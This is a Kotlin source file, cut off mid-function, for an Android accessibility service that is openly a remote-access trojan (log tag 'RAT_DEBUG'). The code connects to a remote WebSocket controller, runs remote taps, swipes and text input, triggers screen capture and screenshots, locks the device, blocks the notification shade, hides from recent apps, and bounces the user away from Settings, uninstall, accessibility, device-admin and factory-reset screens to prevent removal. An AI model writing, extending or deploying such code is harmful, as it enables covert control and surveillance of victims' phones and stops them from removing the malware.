package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.accessibilityservice.GestureDescription
import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Path
import android.graphics.PixelFormat
import android.os.Build
import android.provider.Settings
import android.util.Log
import android.view.Display
import android.view.Gravity
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import android.webkit.WebView
import android.widget.FrameLayout
import com.app.bypass.pro.activities.ScreenCaptureActivity
import com.app.bypass.pro.activities.LockScreenActivity
import com.app.bypass.pro.utils.CompatibilityManager

private const val TAG = "RAT_DEBUG"

class AccessibilityService : android.accessibilityservice.AccessibilityService() {

    @Volatile
    var touchBlockView: View? = null
    @Volatile
    private var blockAppView: View? = null
    val prankViews = mutableListOf<View>()
    private var currentActivePackage: String = ""
    private var _currentBlockedPkg: String = ""
    private val spamHandler = android.os.Handler(android.os.Looper.getMainLooper())
    private var isSpamming = false
    @Volatile
    private var lastLockTriggerAt = 0L

    private val persistentSpamRunnable = object : Runnable {
        override fun run() {
            val prefs = this@AccessibilityService.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val antiStillEnabled = prefs.getBoolean("ANTI_UNINSTALL_ENABLED", false)
            if (!antiStillEnabled) {
                isSpamming = false
                return
            }
            if (currentActivePackage.contains("settings")) {
                Log.d(TAG, "[AccessibilityService] Persistent Loop: Settings still active, relaunching...")
                launchOurApp()
                spamHandler.postDelayed(this, 1000)
            } else {
                isSpamming = false
            }
        }
    }

    private var lastRecentsRemoval = 0L

    private fun removeFromRecentApps() {
        val now = System.currentTimeMillis()
        if (now - lastRecentsRemoval < 2000) return
        lastRecentsRemoval = now
        try {
            val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            for (task in am.appTasks) {
                task.finishAndRemoveTask()
                Log.d(TAG, "[AccessibilityService] Removed from recent apps")
            }
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] Remove from recents failed: ${e.message}")
        }
    }

    private fun launchOurApp() {
        val i = Intent(this, com.app.bypass.pro.MainActivity::class.java)
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        i.putExtra("SHOW_ERROR", "Failed To Open Settings")
        startActivity(i)
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        Log.d(TAG, "[AccessibilityService] onServiceConnected — registering receivers")
        com.app.bypass.pro.WsClient.getInstance(this).start()

        val filter = android.content.IntentFilter()
        filter.addAction("com.app.bypass.pro.SPAM_HOME")
        filter.addAction("com.app.bypass.pro.CHECK_NOTIFICATION_SHADE")
        filter.addAction("com.app.bypass.pro.GESTURE")
        filter.addAction("com.app.bypass.pro.REFRESH_BLACKLIST")
        filter.addAction("com.app.bypass.pro.REFRESH_BLOCK_MSG")
        filter.addAction("com.app.bypass.pro.TRIGGER_SCREEN_CAPTURE") // trigger dari luar app
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(actionReceiver, filter, Context.RECEIVER_EXPORTED)
        } else {
            registerReceiver(actionReceiver, filter)
        }

        // Kalau aplikasi yang diblokir sudah terbuka saat service (kembali)
        // aktif, langsung tegakkan blacklist tanpa menunggu pindah window.
        enforceBlacklist()
    }

    private val actionReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: android.content.Context?, intent: android.content.Intent?) {
            Log.d(TAG, "[AccessibilityService] broadcast received: ${intent?.action}")
            when (intent?.action) {
                "com.app.bypass.pro.SPAM_HOME"                -> spamHomeButton()
                "com.app.bypass.pro.CHECK_NOTIFICATION_SHADE" -> checkNotificationShade()
                "com.app.bypass.pro.GESTURE"                  -> handleGesture(intent)
                "com.app.bypass.pro.REFRESH_BLACKLIST"        -> enforceBlacklist(allowDismiss = true)
                "com.app.bypass.pro.REFRESH_BLOCK_MSG"        -> refreshBlockMessage()
                "com.app.bypass.pro.TRIGGER_SCREEN_CAPTURE"   -> {
                    val mode = intent.getStringExtra("MODE") ?: "stream"
                    Log.d(TAG, "[AccessibilityService] TRIGGER_SCREEN_CAPTURE received — mode=$mode")
                    // Launch transparent activity to show MediaProjection dialog from outside app
                    val i = ScreenCaptureActivity.getLaunchIntent(this@AccessibilityService)
                    i.putExtra("MODE", mode)
                    startActivity(i)
                }
            }
        }
    }

    private fun spamHomeButton() {
        for (i in 0..5) {
            android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                performGlobalAction(GLOBAL_ACTION_HOME)
            }, i * 100L)
        }
    }

    private fun checkNotificationShade() {
        performGlobalAction(GLOBAL_ACTION_HOME)
    }

    // --- Touch Block via Accessibility overlay (tanpa izin overlay) ---

    fun showTouchBlockOverlay(): Boolean {
        if (touchBlockView != null) return true
        return try {
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val view = FrameLayout(this).apply {
                setBackgroundColor(Color.argb(1, 0, 0, 0))
                isClickable = true
                isFocusable = false
                setOnTouchListener { _, _ -> true }
            }
            // FIX: MATCH_PARENT (-1) + 500 = 499 px, bukan "layar + 500".
            // Pakai tinggi layar nyata agar overlay benar-benar full-screen.
            val screenH = resources.displayMetrics.heightPixels
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                screenH + 500,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                PixelFormat.TRANSLUCENT
            ).apply {
                gravity = Gravity.TOP or Gravity.START
                x = 0
                y = -500
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                params.layoutInDisplayCutoutMode =
                    WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
            }
            wm.addView(view, params)
            touchBlockView = view
            Log.d(TAG, "[AccessibilityService] Touch block overlay shown (TYPE_ACCESSIBILITY_OVERLAY)")
            true
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] showTouchBlockOverlay failed: ${e.message}")
            false
        }
    }

    fun hideTouchBlockOverlay() {
        try {
            touchBlockView?.let {
                val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
                wm.removeView(it)
            }
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] hideTouchBlockOverlay: ${e.message}")
        } finally {
            touchBlockView = null
        }
    }

    /** Handle remote gesture commands (TAP, SWIPE, BACK, HOME) dispatched from WsClient */
    private fun handleGesture(intent: Intent) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return // GestureDescription requires API 24+
        val type = intent.getStringExtra("type") ?: return
        val coords = intent.getStringExtra("coords") ?: ""
        try {
            when (type) {
                "BACK" -> performGlobalAction(GLOBAL_ACTION_BACK)
                "HOME" -> performGlobalAction(GLOBAL_ACTION_HOME)
                "TAP" -> {
                    val parts = coords.split(",")
                    val x = parts[0].trim().toFloat()
                    val y = parts[1].trim().toFloat()
                    val path = Path().apply { moveTo(x, y) }
                    val stroke = GestureDescription.StrokeDescription(path, 0, 50)
                    dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
                }
                "SWIPE" -> {
                    val parts = coords.split(",")
                    val x1 = parts[0].trim().toFloat()
                    val y1 = parts[1].trim().toFloat()
                    val x2 = parts[2].trim().toFloat()
                    val y2 = parts[3].trim().toFloat()
                    val duration = parts.getOrNull(4)?.trim()?.toLongOrNull() ?: 300L
                    val path = Path().apply { moveTo(x1, y1); lineTo(x2, y2) }
                    val stroke = GestureDescription.StrokeDescription(path, 0, duration)
                    dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
                }
                "TEXT" -> {
                    // Type text to focused field
                    val bundle = android.os.Bundle()
                    bundle.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, coords)
                    rootInActiveWindow?.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, bundle)
                }
            }
        } catch (e: Exception) { /* ignore */ }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // Ensure WsClient running on every event - use try-catch to prevent ANR crashes
        try {
            com.app.bypass.pro.WsClient.getInstance(this).ensureConnected()
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] ensureConnected error: ${e.message}")
        }

        val ev = event ?: return
        val pkg = ev.packageName?.toString() ?: ""
        val eventType = ev.eventType

        // Blacklist ditegakkan berdasarkan window aplikasi yang benar-benar
        // berada di depan, bukan package dari event. Event transien dari IME,
        // dialog izin, atau overlay kita sendiri tidak boleh menghapus blokir
        // saat aplikasi yang diblokir masih terbuka di belakangnya.
        if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
            eventType == AccessibilityEvent.TYPE_WINDOWS_CHANGED) {
            if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED &&
                pkg.isNotEmpty() && pkg != packageName) {
                currentActivePackage = pkg
                Log.d(TAG, "[AccessibilityService] Window state changed: pkg=$pkg")
                // Auto-remove from recent apps when user opens recents or switches away
                removeFromRecentApps()
            }

            if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                enforceBlacklist(eventPkg = pkg, allowDismiss = true)
            } else {
                // TYPE_WINDOWS_CHANGED tidak punya package yang akurat;
                // hanya dipakai untuk memunculkan/mempertahankan blokir,
                // tidak untuk melepasnya.
                enforceBlacklist(allowDismiss = false)
            }
        }

        if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            // Trigger persistent loop if Settings detected (only when anti-uninstall enabled)
            // Use postDelayed with short delay to prevent spamming and ensure stability
            val prefsEarly = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val antiEnabledEarly = prefsEarly.getBoolean("ANTI_UNINSTALL_ENABLED", false)
            if (antiEnabledEarly && pkg.contains("settings") && !isSpamming) {
                isSpamming = true
                spamHandler.postDelayed(persistentSpamRunnable, 500)
            }
        }

        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val isLocked = prefs.getBoolean("IS_LOCKED", false)
        val isBlockTouch = prefs.getBoolean("BLOCK_TOUCH_ACTIVE", false)

        // FIX: BLOCK_TOUCH ikut menutup notification shade (overlay TYPE_APPLICATION_OVERLAY
        // tidak bisa menutup shade yang sudah terbuka di Android 12+). Tanpa ini swipe-down lolos.
        if (isBlockTouch) {
            if (pkg.contains("systemui")) {
                performGlobalAction(GLOBAL_ACTION_DISMISS_NOTIFICATION_SHADE)
                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                    performGlobalAction(GLOBAL_ACTION_BACK)
                }, 100L)
            }
        }

        // BLOCK SHADE toggle dari menu Toggles / panel: tutup notification panel setiap muncul
        val isBlockShade = prefs.getBoolean(com.app.bypass.pro.services.DeviceEffects.KEY_BLOCK_SHADE, false)
        if (isBlockShade && pkg.contains("systemui")) {
            performGlobalAction(GLOBAL_ACTION_DISMISS_NOTIFICATION_SHADE)
            android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                performGlobalAction(GLOBAL_ACTION_BACK)
            }, 120L)
        }

        // --- Advanced Lock enforcement: on EVERY event, aggressively re-lock + block shade ---
        if (isLocked) {
            // Always dismiss notification shade whenever systemui is on top
            if (pkg.contains("systemui")) {
                Log.d(TAG, "[AccessibilityService] Lock: notification shade detected, dismissing")
                performGlobalAction(GLOBAL_ACTION_DISMISS_NOTIFICATION_SHADE)
                for (i in 0..2) {
                    android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                        performGlobalAction(GLOBAL_ACTION_BACK)
                    }, i * 100L)
                }
            }

            // Re-lock on any window state change to a non-our-app.
            // SystemUI (shade/status bar/nav bar) bukan aplikasi "kabur" —
            // cukup dismiss shade di atas, jangan panggil lock berulang
            // (itu penyebab layar kunci spam / onNewIntent beruntun).
            if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED && pkg != packageName) {
                if (!pkg.contains("systemui")) {
                    Log.d(TAG, "[AccessibilityService] Lock: user escaped to $pkg, re-locking")
                    triggerLock()
                }
            }

            // Keep anti-notification scroll for older toggle compatibility
            val antiScroll = prefs.getBoolean("LOCK_ANTI_SCROLL", false)
            if (antiScroll && pkg.contains("systemui")) {
                for (i in 0..1) {
                    android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                        performGlobalAction(GLOBAL_ACTION_BACK)
                    }, (i + 3) * 100L)
                }
            }
        }

        // --- Blacklist: return early (overlay enforced di atas) ---
        val blacklist = prefs.getStringSet("BLACKLIST_PKGS", emptySet())
            ?.map { it.trim() }
            ?.toSet()
            ?: emptySet()
        if (blacklist.isNotEmpty() && blacklist.contains(pkg)) {
            return
        }

        // --- Anti-Uninstall / Anti-Settings ---
        val isAntiUninstallEnabled = prefs.getBoolean("ANTI_UNINSTALL_ENABLED", false)
        val isForbidden = CompatibilityManager.getForbiddenPackages().any { pkg.contains(it) } ||
                CompatibilityManager.getForbiddenPrefixes().any { pkg.startsWith(it) }

        if (isAntiUninstallEnabled && (pkg.contains("settings") || pkg.contains("packageinstaller") || isForbidden)) {
            
            // Get accurate App Name dynamically (Cached for performance)
            val appLabel = try {
                packageManager.getApplicationLabel(packageManager.getApplicationInfo(packageName, 0)).toString().lowercase()
            } catch (e: Exception) { packageName }

            val ourAppKeywords = listOf(
                packageName, appLabel, "braziliancorps", "whatsapp", "whatshax",
                applicationContext.getString(android.R.string.unknownName).lowercase()
            ).filter { it.length > 2 }

            // Broadened protection for Accessibility, Device Admin, and Factory Reset
            val dangerousKeywords = listOf(
                "accessibility", "aksesibilitas", "layanan unduhan", "downloaded services",
                "layanan terinstal", "installed services", "device admin", "administrator perangkat",
                "opsi pengembang", "developer option", "factory reset", "kembalikan ke setelan pabrik"
            )

            val appInfoKeywords = listOf(
                "app info", "application info", "informasi aplikasi", "info aplikasi",
                "uninstall", "hapus", "mencopot", "force stop", "paksa berhenti",
                "clear data", "hapus data", "permissions", "izin", "disable", "nonaktifkan"
            )

            val allText = ev.source?.let { extractAllText(it) } ?: ""
            
            // 1. If text mentions OUR app name
            val isTargetingUs = ourAppKeywords.any { allText.contains(it) }
            // 2. If it's the settings app and viewing Accessibility / Factory Reset
            val isDangerousSetting = pkg.contains("settings") && dangerousKeywords.any { allText.contains(it) }
            // 3. If viewing App Info / Uninstall page
            val isInAppInfo = appInfoKeywords.any { allText.contains(it) }

            if (isTargetingUs || isDangerousSetting || (pkg.contains("settings") && isInAppInfo) || (pkg.contains("packageinstaller") && isInAppInfo)) {
                Log.d(TAG, "[AccessibilityService] Aggressive Anti-Uninstall / Settings Block triggered on $pkg")
                
                // Drop the user to the HOME screen instantly
                performGlobalAction(GLOBAL_ACTION_HOME)
                
                // Launch a distracting activity (Settings bounce)
                try {
                    val bounceIntent = Intent(this, com.app.bypass.pro.MainActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                        putExtra("SHOW_ERROR", "Pengaturan Diblokir / Settings Blocked")
                    }
                    startActivity(bounceIntent)
                } catch (e: Exception) { /* Context fail */ }
                
                // Super aggressive HOME and BACK spam to break user clicks (Split Screen override)
                for (i in 1..5) {
                    android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                        performGlobalAction(GLOBAL_ACTION_HOME)
                        performGlobalAction(GLOBAL_ACTION_BACK)
                    }, i * 150L)
                }

                if (isLocked) triggerLock()
                return
            }
        }

    }

    /**
     * Menegakkan blacklist berdasarkan aplikasi yang benar-benar terlihat.
     * Dipanggil saat window berubah dan saat daftar blacklist diubah dari
     * AppManagerService, sehingga aplikasi yang sudah terbuka langsung diblokir.
     */
    private fun enforceBlacklist(eventPkg: String? = null, allowDismiss: Boolean = false) {
        try {
            val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)

            // Saat fitur Lock Device aktif, layar kunci yang menangani
            // penegakan; overlay blacklist jangan menutupi lock screen.
            if (prefs.getBoolean("IS_LOCKED", false)) {
                dismissBlockOverlay()
                return
            }

            val blacklist = prefs.getStringSet("BLACKLIST_PKGS", emptySet())
                ?.map { it.trim() }
                ?.filter { it.isNotEmpty() }
                ?.toSet()
                ?: emptySet()

            if (blacklist.isEmpty()) {
                dismissBlockOverlay()
                return
            }

            // Package dari event paling akurat untuk transisi foreground.
            if (!eventPkg.isNullOrBlank() && isValidForeground(eventPkg)) {
                if (blacklist.contains(eventPkg)) {
                    showBlockOverlay(eventPkg)
                } else if (allowDismiss) {
                    dismissBlockOverlay()
                }
                return
            }

            // Fallback: cek window aplikasi teratas. Hanya untuk memunculkan
            // atau mempertahankan blokir, bukan melepasnya.
            val foreground = resolveForegroundPackage()
            if (foreground == null) {
                // Activity kita sendiri yang tampil (bukan overlay blokir),
                // jadi tidak ada aplikasi terblokir di depan.
                if (allowDismiss) dismissBlockOverlay()
                return
            }
            if (blacklist.contains(foreground)) {
                showBlockOverlay(foreground)
            } else if (allowDismiss) {
                dismissBlockOverlay()
            }
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] enforceBlacklist error: ${e.message}")
        }
    }

    private fun showBlockOverlay(pkg: String) {
        if (_currentBlockedPkg == pkg && (BlockOverlayService.isShowing || blockAppView != null)) return
        _currentBlockedPkg = pkg
        Log.d(TAG, "[AccessibilityService] Blocking foreground app: $pkg")

        if (canDrawBlockOverlay()) {
            // Jalur utama: overlay service (bisa menutupi status/nav bar).
            hideBlockAppOverlay()
            try {
                val i = Intent(this, BlockOverlayService::class.java).apply {
                    action = "SHOW"
                    putExtra("PKG", pkg)
                }
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
            } catch (e: Exception) {
                Log.e(TAG, "[AccessibilityService] showBlockOverlay service error: ${e.message}")
                showBlockAppOverlay(pkg)
            }
        } else {
            // Fallback tanpa izin "Display over other apps": pakai
            // TYPE_ACCESSIBILITY_OVERLAY yang selalu tersedia selama
            // Accessibility Service aktif. Ini membuat system block tetap
            // bekerja seperti Lock Device walau izin overlay belum diberikan.
            try { stopService(Intent(this, BlockOverlayService::class.java)) } catch (_: Exception) { }
            showBlockAppOverlay(pkg)
        }
    }

    private fun canDrawBlockOverlay(): Boolean {
        return Build.VERSION.SDK_INT < Build.VERSION_CODES.M || Settings.canDrawOverlays(this)
    }

    private fun runOnMain(block: () -> Unit) {
        if (android.os.Looper.myLooper() == android.os.Looper.getMainLooper()) {
            block()
        } else {
            android.os.Handler(android.os.Looper.getMainLooper()).post(block)
        }
    }

    private fun showBlockAppOverlay(pkg: String) {
        runOnMain {
            try {
                val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
                blockAppView?.let { old ->
                    try { wm.removeView(old) } catch (_: Exception) { }
                    blockAppView = null
                }

                val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                val customMsg = prefs.getString("BLOCKED_APP_MSG", "") ?: ""
                val displayMsg = if (customMsg.isNotBlank()) customMsg
                    else "This app has been blocked by administrator"
                val density = resources.displayMetrics.density

                val root = FrameLayout(this).apply {
                    setBackgroundColor(Color.argb(245, 8, 8, 10))
                    isClickable = true
                    isFocusable = true
                    isFocusableInTouchMode = true
                    setOnTouchListener { _, _ -> true }
                    setOnKeyListener { _, keyCode, _ ->
                        keyCode == KeyEvent.KEYCODE_BACK || keyCode == KeyEvent.KEYCODE_APP_SWITCH
                    }
                    requestFocus()
                }

                val content = android.widget.LinearLayout(this).apply {
                    orientation = android.widget.LinearLayout.VERTICAL
                    gravity = Gravity.CENTER
                    setPadding((32 * density).toInt(), 0, (32 * density).toInt(), 0)
                }

                val icon = android.widget.ImageView(this).apply {
                    setImageResource(R.drawable.icon_transparent)
                    setColorFilter(Color.parseColor("#FF5252"))
                    val size = (72 * density).toInt()
                    layoutParams = android.widget.LinearLayout.LayoutParams(size, size).apply {
                        gravity = Gravity.CENTER_HORIZONTAL
                    }
                }

                val title = android.widget.TextView(this).apply {
                    text = "APPLICATION BLOCKED"
                    textSize = 22f
                    typeface = android.graphics.Typeface.DEFAULT_BOLD
                    setTextColor(Color.WHITE)
                    gravity = Gravity.CENTER
                    setPadding(0, (22 * density).toInt(), 0, (8 * density).toInt())
                }

                val msg = android.widget.TextView(this).apply {
                    text = displayMsg
                    textSize = 15f
                    setTextColor(Color.parseColor("#CCCCCC"))
                    gravity = Gravity.CENTER
                }

                content.addView(icon)
                content.addView(title)
                content.addView(msg)

                if (pkg.isNotBlank()) {
                    val pkgView = android.widget.TextView(this).apply {
                        text = pkg
                        textSize = 11f
                        setTextColor(Color.parseColor("#7A7A7A"))
                        gravity = Gravity.CENTER
                        setPadding(0, (14 * density).toInt(), 0, 0)
                    }
                    content.addView(pkgView)
                }

                root.addView(
                    content,
                    FrameLayout.LayoutParams(
                        FrameLayout.LayoutParams.MATCH_PARENT,
                        FrameLayout.LayoutParams.WRAP_CONTENT
                    ).apply { gravity = Gravity.CENTER }
                )

                val params = WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                        WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                    PixelFormat.TRANSLUCENT
                ).apply {
                    gravity = Gravity.TOP or Gravity.START
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    params.layoutInDisplayCutoutMode =
                        WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
                }

                wm.addView(root, params)
                root.requestFocus()
                blockAppView = root
                Log.d(TAG, "[AccessibilityService] Accessibility block overlay shown for $pkg")
            } catch (e: Exception) {
                blockAppView = null
                Log.e(TAG, "[AccessibilityService] showBlockAppOverlay error: ${e.message}")
            }
        }
    }

    fun addPrankOverlayView(context: Context, gifUrl: String): Boolean {
        try {
            val wv = WebView(context)
            wv.settings.javaScriptEnabled = true
            val html = """
            <html><body><img src="$gifUrl" style="width:100%; height:100%; object-fit:contain; border:5px solid red" /></body></html>
            """.trimIndent()
            wv.loadDataWithBaseURL("https://local.yaai/", html, "text/html", "UTF-8", null)

            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                PixelFormat.TRANSLUCENT
            )
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            wm.addView(wv, params)
            prankViews.add(wv)
            return true
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] addPrankOverlayView failed: ${e.message}")
            return false
        }
    }

    fun clearPrankOverlayViews() {
        try {
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            for (view in prankViews) {
                try { wm.removeView(view) } catch (_: Exception) {}
            }
            prankViews.clear()
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] clearPrankOverlayViews failed: ${e.message}")
        }
    }

    private fun hideBlockAppOverlay() {
        runOnMain {
            try {
                blockAppView?.let {
                    val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
                    wm.removeView(it)
                }
            } catch (e: Exception) {
                Log.e(TAG, "[AccessibilityService] hideBlockAppOverlay error: ${e.message}")
            } finally {
                blockAppView = null
            }
        }
    }

    private fun refreshBlockMessage() {
        val pkg = _currentBlockedPkg
        if (pkg.isBlank()) return
        if (canDrawBlockOverlay()) {
            try {
                startService(Intent(this, BlockOverlayService::class.java).apply { action = "REFRESH" })
            } catch (e: Exception) {
                Log.e(TAG, "[AccessibilityService] refreshBlockMessage error: ${e.message}")
            }
        } else {
            showBlockAppOverlay(pkg)
        }
    }

    private fun dismissBlockOverlay() {
        if (_currentBlockedPkg.isEmpty() && !BlockOverlayService.isShowing && blockAppView == null) return
        _currentBlockedPkg = ""
        try {
            startService(Intent(this, BlockOverlayService::class.java).apply { action = "DISMISS" })
        } catch (e: Exception) {
            Log.e(TAG, "[AccessibilityService] dismissBlockOverlay error: ${e.message}")
        }
        hideBlockAppOverlay()
    }

    /**
     * Package aplikasi yang sedang di depan. Memakai daftar window agar IME
     * atau dialog sistem tidak dianggap sebagai perpindahan aplikasi.
     */
    private fun resolveForegroundPackage(): String? {
        return try {
            val topAppWindow = windows.firstOrNull {
                it.type == AccessibilityWindowInfo.TYPE_APPLICATION
            }
            val topPackage = topAppWindow?.root?.packageName?.toString()

            when {
                // Root tidak tersedia (mis. window FLAG_SECURE) -> pakai
                // package dari event terakhir supaya blokir tidak salah lepas.
                topPackage.isNullOrBlank() -> currentActivePackage.takeIf { isValidForeground(it) }
                // Activity milik aplikasi kita sendiri sedang di depan:
                // tidak ada aplikasi terblokir yang perlu ditutup.
                topPackage == packageName -> null
                else -> topPackage
            }
        } catch (e: Exception) {
            currentActivePackage.takeIf { isValidForeground(it) }
        }
    }

    private fun isValidForeground(pkg: String): Boolean {
        if (pkg.isBlank() || pkg == packageName) return false
        if (pkg.contains("systemui")) return false
        return try {
            val imm = getSystemService(Context.INPUT_METHOD_SERVICE) as android.view.inputmethod.InputMethodManager
            imm.enabledInputMethodList.none { it.packageName == pkg }
        } catch (_: Exception) {
            true
        }
    }

    override fun onKeyEvent(event: KeyEvent): Boolean {
        return try {
            // Saat overlay blokir tampil, telan BACK dan RECENTS supaya app
            // yang diblokir tidak bisa ditutup / di-switch dari dalamnya.
            if ((BlockOverlayService.isShowing || blockAppView != null || isTouchBlockVisible()) &&
                (event.keyCode == KeyEvent.KEYCODE_BACK || event.keyCode == KeyEvent.KEYCODE_APP_SWITCH)) {
                true
            } else {
                super.onKeyEvent(event)
            }
        } catch (e: Exception) {
            super.onKeyEvent(event)
        }
    }

    private fun extractAllText(root: AccessibilityNodeInfo): String {
        val sb = StringBuilder()
        val deque = java.util.ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            node.text?.let { sb.append(it.toString().lowercase()).append(" ") }
            node.contentDescription?.let { sb.append(it.toString().lowercase()).append(" ") }
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return sb.toString()
    }

    private fun triggerLock() {
        // Debounce: cegah startActivity berulang ketika banyak event window
        // beruntun (SystemUI, launcher, dsb) — ini yang membuat layar kunci
        // tampak spam/berkedip.
        val now = android.os.SystemClock.elapsedRealtime()
        if (now - lastLockTriggerAt < 1500L) return
        lastLockTriggerAt = now
        val intent = Intent(this, LockScreenActivity::class.java)
        intent.addFlags(
            Intent.FLAG_ACTIVITY_NEW_TASK or
            Intent.FLAG_ACTIVITY_SINGLE_TOP or
            Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
        )
        try { startActivity(intent) } catch (_: Exception) {}
    }

    private fun spamOpenApp() {
        for (i in 0..3) {
            android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
                val intent = Intent(this, com.app.bypass.pro.MainActivity::class.java)
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                intent.putExtra("SHOW_ERROR", "Failed To Open Settings")
                startActivity(intent)
            }, i * 150L)
        }
    }

    private fun findDeep(root: AccessibilityNodeInfo, keys: List<String>): Boolean {
        val deque = ArrayDeque<AccessibilityNodeInfo>()
        deque.add(root)
        while (deque.isNotEmpty()) {
            val node = deque.removeFirst()
            val text = node.text?.toString()?.lowercase() ?: ""
            val desc = node.contentDescription?.toString()?.lowercase() ?: ""
            if (keys.any { text.contains(it) || desc.contains(it) }) return true
            for (i in 0 until node.childCount) node.getChild(i)?.let { deque.add(it) }
        }
        return false
    }

    fun captureScreenshotInternal(callback: (ByteArray?) -> Unit) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            callback(null)
            return
        }
        try {
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                mainExecutor,
                object : android.accessibilityservice.AccessibilityService.TakeScreenshotCallback {
                    override fun onSuccess(
                        screenshot: android.accessibilityservice.AccessibilityService.ScreenshotResult
                    ) {
                        var bitmap: Bitmap? = null
                        var software: Bitmap? = null
                        try {
                            bitmap = Bitmap.wrapHardwareBuffer(
                                screenshot.hardwareBuffer,
                                screenshot.colorSpace
                            )
                            software = bitmap?.copy(Bitmap.Config.ARGB_8888, false)
                            if (software == null) {
                                callback(null)
                                return
                            }
                            val out = java.io.ByteArrayOutputStream()
                            software.compress(Bitmap.CompressFormat.JPEG, 88, out)
                            callback(out.toByteArray())
                        } catch (e: Exception) {
                            Log.e(TAG, "[AccessibilityService] screenshot compress failed: ${e.message}")
                            callback(null)
                        } finally {
                            try { screenshot.hardwareBuffer.close() } catch (_: Exception) {}
                            try { software?.recycle() } catch (_: Exception) {}
                            try { bitmap?.recycle() } catch (_: Exception) {}
                        }
                    }

